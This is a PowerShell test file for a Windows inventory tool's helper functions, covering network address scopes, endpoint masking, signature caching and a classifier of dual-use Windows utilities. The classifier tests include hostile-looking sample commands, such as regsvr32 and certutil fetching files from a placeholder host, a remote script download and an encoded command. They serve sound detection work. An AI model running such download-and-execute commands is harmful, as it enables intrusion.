# PC Inspector - testes automatizados de funções auxiliares e exportação
# Compatível com Windows PowerShell 5.1 e PowerShell 7.
# Não inicia a interface, não consulta o sistema e não altera arquivos do Windows.

$ErrorActionPreference = "Stop"
$script:Passed = 0
$script:Failed = 0

function Assert-Equal {
    param(
        [string]$Name,
        $Expected,
        $Actual
    )

    if ($Actual -cne $Expected) {
        throw ("{0}: esperado <{1}>, recebido <{2}>" -f $Name, $Expected, $Actual)
    }
}

function Invoke-Test {
    param(
        [string]$Name,
        [scriptblock]$Test
    )

    try {
        & $Test
        $script:Passed++
        Write-Host ("PASS  {0}" -f $Name) -ForegroundColor Green
    } catch {
        $script:Failed++
        Write-Host ("FAIL  {0}: {1}" -f $Name, $_.Exception.Message) -ForegroundColor Red
    }
}

$projectRoot = Split-Path -Parent $PSScriptRoot
$sourcePath = Join-Path $projectRoot "PC-Inspector.ps1"

if (-not (Test-Path -LiteralPath $sourcePath -PathType Leaf)) {
    throw "PC-Inspector.ps1 não encontrado em: $sourcePath"
}

$sourceText = [System.IO.File]::ReadAllText($sourcePath)

$tokens = $null
$parseErrors = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile(
    $sourcePath,
    [ref]$tokens,
    [ref]$parseErrors
)

if ($parseErrors.Count -gt 0) {
    $messages = @($parseErrors | ForEach-Object { $_.Message }) -join "; "
    throw "O script principal contém erro(s) de sintaxe: $messages"
}

# Import only the functions under test. The WinForms interface and all
# Windows inventory queries remain unloaded and are never executed.
$functionsToLoad = @(
    "ConvertTo-FirewallProfileLabel",
    "Get-DefenderHistoryLabel",
    "Get-StartupLocationContext",
    "Get-ShortcutExecutablePath",
    "Test-SafeFilePath",
    "Get-ProcessContext",
    "Get-NetworkAddressScope",
    "Mask-NetworkEndpoint",
    "Mask-UserProfilePath",
    "Protect-ExportValue",
    "Protect-ExportObject",
    "ConvertTo-SafeCsvValue",
    "ConvertTo-CsvField",
    "Write-ExportCsv",
    "ConvertFrom-PnpDeviceState",
    "Get-FileCacheKey",
    "Get-FileCacheKeyFromItem",
    "Get-AuthenticodeSignerName",
    "Get-LolbinUsageAssessment"
)

foreach ($functionName in $functionsToLoad) {
    $functionAst = $ast.Find({
        param($node)
        $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $node.Name -eq $functionName
    }, $true)

    if ($null -eq $functionAst) {
        throw "Função não encontrada no script principal: $functionName"
    }

    Invoke-Expression $functionAst.Extent.Text
}

# Test-SafeFilePath uses a stub for Test-Path so tests never depend on
# files, permissions, or directories present on the machine running the suite.
$script:MockPathResults = @{
    "C:\Tests\exists.exe" = $true
    "\\server\share\tool.exe" = $true
}
$script:MockPathError = $false
function Test-Path {
    param(
        [string]$LiteralPath,
        [string]$PathType,
        [string]$ErrorAction
    )
    if ($script:MockPathError) { throw "Falha simulada de Test-Path." }
    return [bool]$script:MockPathResults[$LiteralPath]
}

# Test-SafeFilePath
Invoke-Test "Caminho absoluto existente é aceito" {
    Assert-Equal "Existing path" $true (Test-SafeFilePath "C:\Tests\exists.exe")
}
Invoke-Test "Caminho absoluto inexistente é rejeitado" {
    Assert-Equal "Missing path" $false (Test-SafeFilePath "C:\Tests\missing.exe")
}
Invoke-Test "Caminho UNC absoluto pode ser aceito" {
    Assert-Equal "UNC path" $true (Test-SafeFilePath "\\server\share\tool.exe")
}
Invoke-Test "Caminho relativo é rejeitado sem consultar o sistema" {
    Assert-Equal "Relative path" $false (Test-SafeFilePath "tools\app.exe")
}
Invoke-Test "Caminho vazio é rejeitado" {
    Assert-Equal "Empty path" $false (Test-SafeFilePath "")
}
Invoke-Test "Caminho nulo é rejeitado" {
    Assert-Equal "Null path" $false (Test-SafeFilePath $null)
}
Invoke-Test "Caminho com delimitadores de placeholder é rejeitado" {
    Assert-Equal "Placeholder path" $false (Test-SafeFilePath "C:\Tests\<app>.exe")
}
Invoke-Test "Falha na consulta de existência retorna falso" {
    $script:MockPathError = $true
    try {
        Assert-Equal "Path query failure" $false (Test-SafeFilePath "C:\Tests\exists.exe")
    } finally {
        $script:MockPathError = $false
    }
}


# Fase 1: helpers de confiabilidade e classificação factual
Invoke-Test "Firewall Domain é normalizado para Domínio" {
    Assert-Equal "Firewall Domain" "Domínio" (ConvertTo-FirewallProfileLabel "Domain")
}
Invoke-Test "Firewall Private é normalizado para Privado" {
    Assert-Equal "Firewall Private" "Privado" (ConvertTo-FirewallProfileLabel "Private")
}
Invoke-Test "Firewall Public é normalizado para Público" {
    Assert-Equal "Firewall Public" "Público" (ConvertTo-FirewallProfileLabel "Public")
}
Invoke-Test "Nome de perfil desconhecido é preservado" {
    Assert-Equal "Unknown firewall profile" "Work" (ConvertTo-FirewallProfileLabel "Work")
}
Invoke-Test "Histórico Defender descreve registros sem alegar recência" {
    Assert-Equal "Defender history" "3 registro(s) no histórico" (Get-DefenderHistoryLabel 3)
}
Invoke-Test "Histórico Defender vazio é descrito corretamente" {
    Assert-Equal "Empty Defender history" "Nenhum registro no histórico" (Get-DefenderHistoryLabel 0)
}
Invoke-Test "Atalho separa caminho do executável dos argumentos" {
    Assert-Equal "Shortcut target" "C:\Program Files\App\app.exe" (Get-ShortcutExecutablePath -TargetPath "C:\Program Files\App\app.exe" -Arguments "--profile teste")
}
Invoke-Test "Tarefa Microsoft/Windows é descrita pela localização, não como identidade" {
    Assert-Equal "Task location" "Localização: pasta de tarefas Microsoft/Windows" (Get-StartupLocationContext -TaskPath "\Microsoft\Windows\Update\")
}
Invoke-Test "Pasta Windows é informação de localização" {
    Assert-Equal "Windows location" "Localização: pasta do Windows" (Get-StartupLocationContext -Executable "C:\Windows\System32\app.exe")
}
Invoke-Test "Program Files é informação de localização" {
    Assert-Equal "Program Files location" "Localização: Program Files" (Get-StartupLocationContext -Executable "C:\Program Files\Vendor\app.exe")
}
Invoke-Test "Program Files x86 é informação de localização" {
    Assert-Equal "Program Files x86 location" "Localização: Program Files" (Get-StartupLocationContext -Executable "C:\Program Files (x86)\Vendor\app.exe")
}
Invoke-Test "Fornecedor desconhecido não recebe classificação de confiança por caminho" {
    Assert-Equal "Unknown location" "Localização não classificada" (Get-StartupLocationContext -Executable "D:\Temp\app.exe")
}

# Get-ProcessContext
Invoke-Test "Processo PID 4 é classificado como núcleo do Windows" {
    Assert-Equal "PID 4" "Núcleo do Windows" (Get-ProcessContext -Name "System" -ProcessId 4 -Path "")
}
Invoke-Test "Processo central do Windows é reconhecido" {
    Assert-Equal "LSASS" "Componente central do Windows" (Get-ProcessContext -Name "lsass.exe" -ProcessId 700 -Path "")
}
Invoke-Test "svchost é reconhecido como host de serviços" {
    Assert-Equal "svchost" "Host de serviços do Windows" (Get-ProcessContext -Name "svchost.exe" -ProcessId 800 -Path "C:\Windows\System32\svchost.exe")
}
Invoke-Test "Executável na pasta Windows recebe contexto correspondente" {
    Assert-Equal "Windows path" "Executável localizado na pasta do Windows" (Get-ProcessContext -Name "app.exe" -ProcessId 900 -Path "C:\Windows\System32\app.exe")
}
Invoke-Test "Executável fora da pasta Windows exige avaliação de origem" {
    Assert-Equal "User path" "Caminho disponível; origem precisa ser avaliada" (Get-ProcessContext -Name "app.exe" -ProcessId 901 -Path "C:\Program Files\Vendor\app.exe")
}
Invoke-Test "Caminho indisponível não é classificado como ameaça" {
    Assert-Equal "No path" "Origem não confirmada (caminho indisponível)" (Get-ProcessContext -Name "app.exe" -ProcessId 902 -Path "")
}

# Get-NetworkAddressScope
Invoke-Test "IPv4 curinga representa todas as interfaces" {
    Assert-Equal "IPv4 wildcard" "Todas as interfaces" (Get-NetworkAddressScope "0.0.0.0")
}
Invoke-Test "IPv6 curinga representa todas as interfaces" {
    Assert-Equal "IPv6 wildcard" "Todas as interfaces" (Get-NetworkAddressScope "::")
}
Invoke-Test "IPv4 loopback é reconhecido" {
    Assert-Equal "IPv4 loopback" "Loopback" (Get-NetworkAddressScope "127.0.0.1")
}
Invoke-Test "IPv6 loopback é reconhecido" {
    Assert-Equal "IPv6 loopback" "Loopback" (Get-NetworkAddressScope "::1")
}
Invoke-Test "Faixa privada 10/8 é reconhecida" {
    Assert-Equal "10/8" "Privado (rede local)" (Get-NetworkAddressScope "10.20.30.40")
}
Invoke-Test "Limite inferior privado 172.16 é reconhecido" {
    Assert-Equal "172.16" "Privado (rede local)" (Get-NetworkAddressScope "172.16.0.1")
}
Invoke-Test "Limite superior privado 172.31 é reconhecido" {
    Assert-Equal "172.31" "Privado (rede local)" (Get-NetworkAddressScope "172.31.255.254")
}
Invoke-Test "172.32 não é classificado como privado" {
    Assert-Equal "172.32" "Externo" (Get-NetworkAddressScope "172.32.0.1")
}
Invoke-Test "Faixa privada 192.168/16 é reconhecida" {
    Assert-Equal "192.168" "Privado (rede local)" (Get-NetworkAddressScope "192.168.1.10")
}
Invoke-Test "IPv4 link-local é reconhecido" {
    Assert-Equal "IPv4 link-local" "Link-local" (Get-NetworkAddressScope "169.254.10.20")
}
Invoke-Test "Multicast IPv4 é classificado como especial/reservado" {
    Assert-Equal "Multicast" "Especial/reservado" (Get-NetworkAddressScope "224.0.0.1")
}
Invoke-Test "IPv4 público é classificado como externo" {
    Assert-Equal "Public IPv4" "Externo" (Get-NetworkAddressScope "8.8.8.8")
}
Invoke-Test "IPv6 unique-local é reconhecido como privado" {
    Assert-Equal "IPv6 ULA" "Privado (rede local)" (Get-NetworkAddressScope "fc00::1")
}
Invoke-Test "IPv6 link-local é reconhecido" {
    Assert-Equal "IPv6 link-local" "Link-local" (Get-NetworkAddressScope "fe80::1")
}
Invoke-Test "Endereço inválido não é classificado" {
    Assert-Equal "Invalid address" "Não identificado" (Get-NetworkAddressScope "endereco-invalido")
}
Invoke-Test "Endereço vazio não é classificado" {
    Assert-Equal "Empty address" "Não identificado" (Get-NetworkAddressScope "")
}

# Mask-NetworkEndpoint
Invoke-Test "Endpoint vazio permanece vazio" {
    Assert-Equal "Empty endpoint" "" (Mask-NetworkEndpoint "")
}
Invoke-Test "Marcador de ausência permanece inalterado" {
    Assert-Equal "Dash endpoint" "—" (Mask-NetworkEndpoint "—")
}
Invoke-Test "IPv4 privado mantém os três primeiros octetos e a porta" {
    Assert-Equal "Private IPv4 mask" "192.168.1.*:443" (Mask-NetworkEndpoint "192.168.1.25:443")
}
Invoke-Test "IPv4 público mascara os dois últimos octetos e mantém a porta" {
    Assert-Equal "Public IPv4 mask" "8.8.*.*:53" (Mask-NetworkEndpoint "8.8.8.8:53")
}
Invoke-Test "IPv4 loopback permanece visível" {
    Assert-Equal "Loopback endpoint" "127.0.0.1:80" (Mask-NetworkEndpoint "127.0.0.1:80")
}
Invoke-Test "IPv4 curinga permanece visível" {
    Assert-Equal "Wildcard endpoint" "0.0.0.0:8080" (Mask-NetworkEndpoint "0.0.0.0:8080")
}
Invoke-Test "IPv6 loopback permanece visível" {
    Assert-Equal "IPv6 loopback endpoint" "[::1]:443" (Mask-NetworkEndpoint "[::1]:443")
}
Invoke-Test "IPv6 público mascara os quatro grupos finais e mantém a porta" {
    Assert-Equal "IPv6 public mask" "[2001:0db8:85a3:0000:****:****:****:****]:443" (Mask-NetworkEndpoint "[2001:db8:85a3::8a2e:370:7334]:443")
}
Invoke-Test "IPv4 privado 10/8 mascara somente o último octeto" {
    Assert-Equal "Private 10/8 mask" "10.0.0.*:8080" (Mask-NetworkEndpoint "10.0.0.25:8080")
}
Invoke-Test "IPv6 ULA preserva os quatro primeiros grupos e a porta" {
    Assert-Equal "IPv6 ULA mask" "[fd12:3456:789a:bcde:****:****:****:****]:8443" (Mask-NetworkEndpoint "[fd12:3456:789a:bcde:1234:5678:9abc:def0]:8443")
}
Invoke-Test "IPv6 não especificado permanece visível" {
    Assert-Equal "IPv6 wildcard endpoint" "[::]:443" (Mask-NetworkEndpoint "[::]:443")
}
Invoke-Test "Endpoint sem porta não é alterado" {
    Assert-Equal "Endpoint without port" "8.8.8.8" (Mask-NetworkEndpoint "8.8.8.8")
}
Invoke-Test "Texto que não é endpoint permanece inalterado" {
    Assert-Equal "Non-endpoint text" "conexão local" (Mask-NetworkEndpoint "conexão local")
}

Invoke-Test "Chave calculada a partir de FileInfo coincide com a chave por caminho" {
    $tempFile = [System.IO.Path]::GetTempFileName()
    try {
        $file = Get-Item -LiteralPath $tempFile
        $fromItem = Get-FileCacheKeyFromItem -File $file
        $fromPath = Get-FileCacheKey -Path $tempFile
        Assert-Equal "FileInfo cache key" $fromPath $fromItem
    } finally {
        Remove-Item -LiteralPath $tempFile -Force -ErrorAction SilentlyContinue
    }
}
Invoke-Test "Chave de cache de arquivo é estável enquanto metadados não mudam" {
    $tempFile = [System.IO.Path]::GetTempFileName()
    try {
        $first = Get-FileCacheKey -Path $tempFile
        $second = Get-FileCacheKey -Path $tempFile
        Assert-Equal "Stable cache key" $first $second
    } finally {
        Remove-Item -LiteralPath $tempFile -Force -ErrorAction SilentlyContinue
    }
}
Invoke-Test "Chave de cache muda quando tamanho do arquivo muda" {
    $tempFile = [System.IO.Path]::GetTempFileName()
    try {
        $first = Get-FileCacheKey -Path $tempFile
        [System.IO.File]::AppendAllText($tempFile, "updated")
        $second = Get-FileCacheKey -Path $tempFile
        if ($first -ceq $second) { throw "A chave não mudou após alteração do tamanho." }
    } finally {
        Remove-Item -LiteralPath $tempFile -Force -ErrorAction SilentlyContinue
    }
}
Invoke-Test "Caminho inexistente mantém chave estável até o arquivo aparecer" {
    $tempFile = Join-Path $env:TEMP ([guid]::NewGuid().ToString("N") + ".missing")
    try {
        $missingKey1 = Get-FileCacheKey -Path $tempFile
        $missingKey2 = Get-FileCacheKey -Path $tempFile
        Assert-Equal "Missing path stable key" $missingKey1 $missingKey2
        [System.IO.File]::WriteAllText($tempFile, "created")
        $existingKey = Get-FileCacheKey -Path $tempFile
        if ($missingKey1 -ceq $existingKey) { throw "A chave não mudou quando o arquivo passou a existir." }
    } finally {
        Remove-Item -LiteralPath $tempFile -Force -ErrorAction SilentlyContinue
    }
}
Invoke-Test "Chave de cache muda quando data de modificação muda" {
    $tempFile = [System.IO.Path]::GetTempFileName()
    try {
        $first = Get-FileCacheKey -Path $tempFile
        $file = Get-Item -LiteralPath $tempFile
        $file.LastWriteTimeUtc = $file.LastWriteTimeUtc.AddMinutes(-5)
        $second = Get-FileCacheKey -Path $tempFile
        if ($first -ceq $second) { throw "A chave não mudou após alteração da data de modificação." }
    } finally {
        Remove-Item -LiteralPath $tempFile -Force -ErrorAction SilentlyContinue
    }
}
Invoke-Test "Caches de assinatura usam caminho e metadados do arquivo" {
    $source = Get-Content -LiteralPath $sourcePath -Raw
    if ($source -match '\$script:(?:SignatureCache|StartupSignatureCache|PublisherCache)(?:\.ContainsKey\(|\[)(?:\$path|\$Executable|\$executable|\$targetPath|\$driverPath|\$Path)(?![A-Za-z0-9_])') {
        throw "Foi encontrado acesso ao cache usando somente o caminho."
    }
    if ($source -notmatch 'Get-FileCacheKey\s+-Path\s+\$driverPath') {
        throw "Cache de assinatura de drivers não usa metadados."
    }
}
Invoke-Test "Signatário Authenticode é extraído separadamente do fabricante" {
    $certificate = [pscustomobject]@{}
    Add-Member -InputObject $certificate -MemberType ScriptMethod -Name GetNameInfo -Value {
        param($nameType, $forIssuer)
        return "Mock Signer"
    }
    $signature = [pscustomobject]@{Status="Valid";SignerCertificate=$certificate}
    Assert-Equal "Valid signature signer" "Mock Signer" (Get-AuthenticodeSignerName -Signature $signature)
}
Invoke-Test "Assinatura inválida não fornece signatário confirmado" {
    $certificate = [pscustomobject]@{}
    Add-Member -InputObject $certificate -MemberType ScriptMethod -Name GetNameInfo -Value {
        param($nameType, $forIssuer)
        return "Mock Signer"
    }
    $signature = [pscustomobject]@{Status="NotSigned";SignerCertificate=$certificate}
    Assert-Equal "Unsigned file signer" "" (Get-AuthenticodeSignerName -Signature $signature)
}
Invoke-Test "Avaliação de inicialização expõe fabricante e signatário em campos distintos" {
    $startup = $ast.Find({
        param($node)
        $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $node.Name -eq "Get-StartupFileAssessment"
    }, $true)
    if ($null -eq $startup) { throw "Get-StartupFileAssessment não encontrada." }
    $body = $startup.Extent.Text
    if ($body -notmatch 'Fabricante=\$manufacturer;Signatário=\$signer' -or
        $body -notmatch '\$signer\s*=\s*Get-ExecutablePublisher\s+-Path\s+\$Executable\s+-CacheKey\s+\$executableCacheKey') {
        throw "Fabricante e signatário não são expostos separadamente na avaliação de inicialização."
    }
}
Invoke-Test "Serviços não usam certificado como substituto do fabricante declarado" {
    $service = $ast.Find({
        param($node)
        $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $node.Name -eq "Get-ServiceInventory"
    }, $true)
    if ($null -eq $service) { throw "Get-ServiceInventory não encontrada." }
    $body = $service.Extent.Text
    if ($body -match '\$manufacturer\s*=\s*\$certificateName' -or
        $body -match '\$manufacturer\s*=\s*Get-ExecutablePublisher') {
        throw "O signatário ainda é usado como fabricante."
    }
    if ($body -notmatch '\$signer\s*=\s*Get-ExecutablePublisher\s+-Path\s+\$targetPath' -or
        $body -notmatch 'Signatário\s*=\s*\$signer') {
        throw "O signatário do arquivo avaliado não é exposto separadamente."
    }
}
Invoke-Test "Tarefas agendadas agregam signatários sem misturar fabricante" {
    $startupInventory = $ast.Find({
        param($node)
        $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $node.Name -eq "Get-StartupInventory"
    }, $true)
    if ($null -eq $startupInventory) { throw "Get-StartupInventory não encontrada." }
    $body = $startupInventory.Extent.Text
    if ($body -notmatch '\$signer\s*=\s*\(\(\$assessments\s*\|\s*ForEach-Object\s*\{\s*\$_\.Signatário') {
        throw "Signatários das ações não são agregados nas tarefas."
    }
    if ($body -notmatch 'Signatário\s*=\s*\$signer') {
        throw "A coluna Signatário não é preenchida nas tarefas."
    }
}
Invoke-Test "Estado PnP código zero indica funcionamento correto" {
    Assert-Equal "PnP code zero" "Funcionando corretamente" (ConvertFrom-PnpDeviceState 0)
}
Invoke-Test "Estado PnP código não zero preserva o código sem inferir ameaça" {
    Assert-Equal "PnP nonzero" "Problema informado pelo Windows (código 10)" (ConvertFrom-PnpDeviceState 10)
}
Invoke-Test "Estado PnP ausente não é tratado como erro" {
    Assert-Equal "PnP null" "Não informado pelo Windows" (ConvertFrom-PnpDeviceState $null)
}
Invoke-Test "Estado PnP não numérico permanece não interpretado" {
    Assert-Equal "PnP invalid" "Não interpretado pelo Windows" (ConvertFrom-PnpDeviceState "indisponível")
}
Invoke-Test "Inventário PnP usa estado da entidade e não estado de execução de driver" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-DriverInventory"
    }, $true)
    if ($null -eq $node) { throw "Get-DriverInventory não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch 'ConvertFrom-PnpDeviceState\s+-ConfigManagerErrorCode\s+\$pnpEntity\.ConfigManagerErrorCode' -or
        $body -notmatch 'Estado\s*=\s*\$deviceState') {
        throw "O estado PnP não deriva do código de configuração da entidade."
    }
    if ($body -match 'Estado\s*=\s*"Não consultado nesta classe"') {
        throw "O estado PnP ainda usa o rótulo fixo de não consultado."
    }
}
Invoke-Test "Refresh-All executa etapas isoladas e preserva falhas por etapa" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Refresh-All"
    }, $true)
    if ($null -eq $node) { throw "Refresh-All não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch "Invoke-RefreshStage" -or $body -notmatch "RefreshFailures") {
        throw "Refresh-All não usa o executor isolado de etapas."
    }
}
Invoke-Test "Progresso da coleta permite processar eventos e sinalizar cancelamento" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Update-RefreshHeartbeat"
    }, $true)
    if ($null -eq $node) { throw "Update-RefreshHeartbeat não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch "Application\]::DoEvents" -or $body -notmatch "CancelRefresh") {
        throw "O marcador de progresso não bombeia eventos ou não verifica cancelamento."
    }
}
Invoke-Test "Propriedades PnP são consultadas em lote por dispositivo" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-DriverInventory"
    }, $true)
    if ($null -eq $node) { throw "Get-DriverInventory não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch 'Get-PnpDeviceProperty\s+-InstanceId\s+\$deviceId\s+-KeyName\s+\$propertyNames') {
        throw "A consulta PnP não usa o lote de propriedades."
    }
    if ($body -match 'foreach\s*\(\$propertyName\s+in\s+\$propertyNames\s*\)') {
        throw "Ainda existe uma consulta individual por propriedade."
    }
}
# Fase 3: análise contextual de utilitários legítimos de uso dual
Invoke-Test "Executável comum não é classificado como LOLBin" {
    Assert-Equal "Unrelated executable" "—" (Get-LolbinUsageAssessment -Executable "C:\Windows\System32\notepad.exe" -Arguments "")
}
Invoke-Test "PowerShell sem padrão específico permanece neutro" {
    $result = Get-LolbinUsageAssessment -Executable "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -Arguments "-NoProfile"
    if ($result -notmatch "nenhum padrão específico") { throw "PowerShell sem indicador foi tratado como uso suspeito: $result" }
}
Invoke-Test "PowerShell com comando codificado exige contexto sem afirmar malware" {
    $result = Get-LolbinUsageAssessment -Executable "powershell.exe" -Arguments "-NoProfile -EncodedCommand SQBFAFgA"
    if ($result -notmatch "Requer contexto" -or $result -notmatch "codificado" -or $result -match '(?i)malware|malicioso|ameaça') {        throw "Comando codificado não foi descrito de forma contextual e neutra: $result"
    }
}
Invoke-Test "PowerShell com URL registra referência remota" {
    $result = Get-LolbinUsageAssessment -Executable "pwsh.exe" -Arguments "-Command Invoke-WebRequest https://example.invalid/script.ps1"
    if ($result -notmatch "Referência a conteúdo remoto") { throw "Referência remota não identificada: $result" }
}
Invoke-Test "MSHTA com script inline exige contexto" {
    $result = Get-LolbinUsageAssessment -Executable "mshta.exe" -Arguments "javascript:alert(1)"
    if ($result -notmatch "Requer contexto" -or $result -notmatch "script inline") { throw "Padrão inline do MSHTA não identificado: $result" }
}
Invoke-Test "Host de scripts informa arquivo sem presumir ameaça" {
    $result = Get-LolbinUsageAssessment -Executable "wscript.exe" -Arguments '"C:\Scripts\rotina.vbs"'
    if ($result -notmatch "Uso identificado" -or $result -notmatch "Arquivo de script informado ao host" -or $result -match "Requer contexto|(?i)malware|malicioso") {
        throw "Arquivo de script não foi descrito de forma neutra: $result"
    }
}
Invoke-Test "Rundll32 com DLL e ponto de entrada permanece informativo" {
    $result = Get-LolbinUsageAssessment -Executable "rundll32.exe" -Arguments "C:\Windows\System32\shell32.dll,Control_RunDLL"
    if ($result -notmatch "Uso identificado" -or $result -match "Requer contexto") {
        throw "Uso convencional de DLL foi elevado indevidamente: $result"
    }
}
Invoke-Test "Regsvr32 com referência remota exige contexto" {
    $result = Get-LolbinUsageAssessment -Executable "regsvr32.exe" -Arguments "/s /n /u /i:https://example.invalid/component.sct scrobj.dll"
    if ($result -notmatch "Requer contexto") { throw "Referência remota via Regsvr32 não identificada: $result" }
}
Invoke-Test "Certutil com URL registra padrão de transferência" {
    $result = Get-LolbinUsageAssessment -Executable "certutil.exe" -Arguments "-urlcache -split -f https://example.invalid/file.bin"
    if ($result -notmatch "Requer contexto" -or $result -notmatch "transferência") { throw "Padrão de transferência não identificado: $result" }
}
Invoke-Test "LOLBin sem argumentos disponíveis não é considerado suspeito" {
    $result = Get-LolbinUsageAssessment -Executable "rundll32.exe" -Arguments ""
    if ($result -notmatch "argumentos não disponíveis" -or $result -match '(?i)malware|malicioso|ameaça') {
        throw "Ausência de argumentos foi tratada incorretamente: $result"
    }
}
Invoke-Test "Inventário de processos analisa CommandLine sem expor a linha completa" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-ProcessInventory"
    }, $true)
    if ($null -eq $node) { throw "Get-ProcessInventory não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch '\$p\.CommandLine' -or
        $body -notmatch 'Get-LolbinUsageAssessment\s+-Executable\s+\$usageExecutable' -or
        $body -notmatch '"Uso observado"\s*=\s*\$usageObserved') {
        throw "A coleta de processos não usa CommandLine para gerar a coluna de uso observado."
    }
    if ($body -match 'CommandLine\s*=') { throw "A linha de comando completa está sendo exposta no inventário." }
}
Invoke-Test "Avaliação de inicialização recebe argumentos e expõe uso observado" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-StartupFileAssessment"
    }, $true)
    if ($null -eq $node) { throw "Get-StartupFileAssessment não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch '\[string\]\$Arguments\s*=\s*""' -or
        $body -notmatch 'Get-LolbinUsageAssessment\s+-Executable\s+\$Executable\s+-Arguments\s+\$Arguments' -or
        $body -notmatch 'UsoObservado=\$usageObserved') {
        throw "A avaliação de inicialização não integra a análise contextual."
    }
}
Invoke-Test "Tarefas agendadas encaminham os argumentos da ação para análise" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-StartupInventory"
    }, $true)
    if ($null -eq $node) { throw "Get-StartupInventory não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch 'Get-StartupFileAssessment\s+-Executable\s+\$resolved[^\r\n]*-Arguments\s+\$arguments' -or
        $body -notmatch '"Uso observado"\s*=\s*\$usageObserved') {
        throw "Os argumentos das tarefas agendadas não chegam à análise de uso."
    }
}
Invoke-Test "Inventário de drivers reutiliza o resultado Authenticode para status e signatário" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-DriverInventory"
    }, $true)
    if ($null -eq $node) { throw "Get-DriverInventory não encontrada." }
    $body = $node.Extent.Text
    $systemDriverSection = ($body -split '# PnP''s IsSigned value', 2)[0]
    if ($systemDriverSection -notmatch '\$driverCacheKey\s*=\s*Get-FileCacheKey\s+-Path\s+\$driverPath' -or
        $systemDriverSection -notmatch '\$script:PublisherCache\[\$driverCacheKey\]\s*=\s*Get-AuthenticodeSignerName\s+-Signature\s+\$sig') {
        throw "Status e signatário não compartilham a chave/resultado de assinatura do driver."
    }
    if ($systemDriverSection -match '\$cert\s*=\s*Get-AuthenticodeSignature') {
        throw "A assinatura do driver ainda é consultada novamente apenas para obter o signatário."
    }
    if ($systemDriverSection -notmatch '\$script:PublisherCache\.ContainsKey\(\$driverCacheKey\)') {
        throw "O signatário em cache não é reutilizado."
    }
}

Invoke-Test "Rede avalia assinatura uma vez por caminho entre endpoints TCP e UDP" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-NetworkInventory"
    }, $true)
    if ($null -eq $node) { throw "Get-NetworkInventory não encontrada." }
    $body = $node.Extent.Text
    if ($body -notmatch '\$signatureByPath\s*=\s*@\{') {
        throw "O inventário de rede não possui cache local de assinatura por caminho."
    }
    if (([regex]::Matches($body, '\$signatureByPath\.ContainsKey\(\$signatureLookupKey\)')).Count -ne 2 -or
        ([regex]::Matches($body, '\$signatureByPath\[\$signatureLookupKey\]\s*=\s*\$signature')).Count -ne 2) {
        throw "TCP e UDP não reutilizam a assinatura por caminho."
    }
    if ($body -match 'Get-FileCacheKey\s+-Path\s+\$path\)\)') {
        throw "A chave de metadados ainda é recalculada várias vezes por endpoint."
    }
}

Invoke-Test "Avaliação de inicialização obtém metadados do executável uma única vez" {
    $node = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-StartupFileAssessment"
    }, $true)
    if ($null -eq $node) { throw "Get-StartupFileAssessment não encontrada." }
    $body = $node.Extent.Text
    if (([regex]::Matches($body, 'Get-Item\s+-LiteralPath\s+\$Executable')).Count -ne 1 -or
        $body -match 'Test-Path\s+-LiteralPath\s+\$Executable' -or
        $body -notmatch 'Get-FileCacheKeyFromItem\s+-File\s+\$file') {
        throw "A avaliação de inicialização ainda repete consultas de existência/metadados."
    }
}
Invoke-Test "Cache de signatário calcula metadados do arquivo uma vez por consulta" {
    $publisher = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-ExecutablePublisher"
    }, $true)
    $startup = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-StartupFileAssessment"
    }, $true)
    if ($null -eq $publisher -or $null -eq $startup) { throw "Funções de cache não encontradas." }
    if (([regex]::Matches($publisher.Extent.Text, 'Get-FileCacheKey')).Count -ne 1) {
        throw "Get-ExecutablePublisher recalcula a chave de metadados."
    }
    if ($startup.Extent.Text -notmatch '\$executableCacheKey\s*=\s*Get-FileCacheKeyFromItem\s+-File\s+\$file' -or
        $startup.Extent.Text -match 'Get-FileCacheKey\s+-Path' -or
        $startup.Extent.Text -notmatch 'Get-ExecutablePublisher\s+-Path\s+\$Executable\s+-CacheKey\s+\$executableCacheKey') {
        throw "A avaliação de inicialização não reutiliza os metadados e a chave do arquivo já obtido."
    }
}

Invoke-Test "Rede e Processos compartilham uma única consulta de inventário de processos" {
    $snapshot = $ast.Find({
        param($candidate)
        $candidate -is [System.Management.Automation.Language.FunctionDefinitionAst] -and
            $candidate.Name -eq "Get-ProcessSnapshot"
    }, $true)
